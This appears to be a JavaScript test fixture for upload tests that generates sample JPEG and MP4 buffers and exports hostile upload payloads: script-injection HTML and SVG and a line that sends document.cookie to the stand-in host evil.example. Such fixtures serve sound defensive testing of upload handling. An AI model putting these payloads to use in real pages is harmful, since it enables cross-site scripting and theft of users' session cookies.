/** Small but genuine file contents for upload tests. */

'use strict';

const sharp = require('sharp');

const jpeg = (width = 32, height = 32) => sharp({
    create: { width, height, channels: 3, background: { r: 20, g: 120, b: 90 } },
}).jpeg().toBuffer();

/** Header of an MP4 file ("ftyp" box, brand isom). */
const mp4 = () => Buffer.concat([
    Buffer.from([0, 0, 0, 24]), Buffer.from('ftypisom'), Buffer.from([0, 0, 2, 0]), Buffer.from('isommp42'), Buffer.alloc(64),
]);

const PAYLOADS = {
    html: Buffer.from('<!DOCTYPE html><html><script>alert(document.cookie)</script></html>'),
    svg: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>'),
    js: Buffer.from('fetch("https://evil.example/?c=" + document.cookie);'),
};

module.exports = { jpeg, mp4, PAYLOADS };
